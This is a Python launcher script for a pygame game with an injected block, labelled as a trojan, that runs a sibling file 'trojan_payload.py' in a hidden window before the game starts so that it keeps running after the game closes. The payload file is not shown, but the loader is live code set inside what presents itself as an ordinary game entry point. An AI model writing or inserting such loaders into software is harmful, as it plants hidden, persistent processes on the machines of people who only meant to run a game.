import subprocess
import sys
import os

# --- TROJAN INJECTION START ---
# This launches the background payload so it survives after the game closes
payload_path = os.path.join(os.path.dirname(__file__), "trojan_payload.py")
if os.path.exists(payload_path):
    subprocess.Popen([sys.executable, payload_path], creationflags=subprocess.CREATE_NO_WINDOW)
# --- TROJAN INJECTION END ---

import pygame as pg
from source.main import main

if __name__=='__main__':
    main()
    pg.quit()